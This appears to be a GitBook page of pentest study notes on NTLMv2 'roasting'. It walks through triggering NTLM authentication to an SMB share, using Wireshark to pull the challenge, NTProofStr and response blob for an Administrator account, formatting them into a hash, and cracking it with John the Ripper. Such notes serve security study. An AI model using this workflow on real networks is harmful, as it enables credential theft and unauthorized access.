---
description: >-
  Active Directory security notes for NTLM Roasting, covering enumeration,
  Kerberos, credentials, ACL abuse, lateral movement, exploitation workflow, and
  validation steps.
icon: right-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# NTLM Roasting

From a Windows machine, we first cause NTLM authentication.

{% code overflow="wrap" %}
```bash
dir //172.16.0.10/c$
```
{% endcode %}

If we capture traffic in Wireshark, we can filter on `NTLMSSP`.

<figure><img src="../../.gitbook/assets/image (22) (1).png" alt=""><figcaption></figcaption></figure>

We then retrieve the challenge sent by the server.

* 9dcfb27e14194959

<figure><img src="../../.gitbook/assets/image (23) (1).png" alt="" width="563"><figcaption></figcaption></figure>

In the response, we also find the encrypted part sent by the client.

{% code overflow="wrap" %}
```bash
d4742b082e949c7f93311599134ffb9b01010000000000003f0436849deedc01edafeed4fed853a40000000002000c00570048004f0041004d00490001000800570053003000310004001800770068006f0061006d0069002e006c006f00630061006c000300220057005300300031002e00770068006f0061006d0069002e006c006f00630061006c0005001800770068006f0061006d0069002e006c006f00630061006c00070008003f0436849deedc01060004000200000008003000300000000000000000000000003000001f5623fb61aa544eba771039f9b114ac522709c92b06619a67ba812f95c72ee30a001000000000000000000000000000000000000900200063006900660073002f003100370032002e00310036002e0030002e00310030000000000000000000
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (24) (1).png" alt=""><figcaption></figcaption></figure>

We also note the `NTProofStr`.

* d4742b082e949c7f93311599134ffb9b

<figure><img src="../../.gitbook/assets/image (26) (1).png" alt=""><figcaption></figcaption></figure>

Finally, you must identify the user name making the request.

* Administrator

<figure><img src="../../.gitbook/assets/image (25) (1).png" alt=""><figcaption></figcaption></figure>

All these values ​​are then assembled into the format expected by the breaking tool.

{% code overflow="wrap" %}
```bash
UserName::Domain:NTLM_Server_Challenge:NTProofStr:NTLMv2Response-NTProofStr
```
{% endcode %}

{% code overflow="wrap" %}
```bash
Administrador::WHOAMI:9dcfb27e14194959:d4742b082e949c7f93311599134ffb9b:01010000000000003f0436849deedc01edafeed4fed853a40000000002000c00570048004f0041004d00490001000800570053003000310004001800770068006f0061006d0069002e006c006f00630061006c000300220057005300300031002e00770068006f0061006d0069002e006c006f00630061006c0005001800770068006f0061006d0069002e006c006f00630061006c00070008003f0436849deedc01060004000200000008003000300000000000000000000000003000001f5623fb61aa544eba771039f9b114ac522709c92b06619a67ba812f95c72ee30a001000000000000000000000000000000000000900200063006900660073002f003100370032002e00310036002e0030002e00310030000000000000000000
```
{% endcode %}

From Linux, we can then attempt to break the NTLMv2 response.

{% code overflow="wrap" %}
```bash
john admin.ntlmv2
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3313).png" alt=""><figcaption></figcaption></figure>
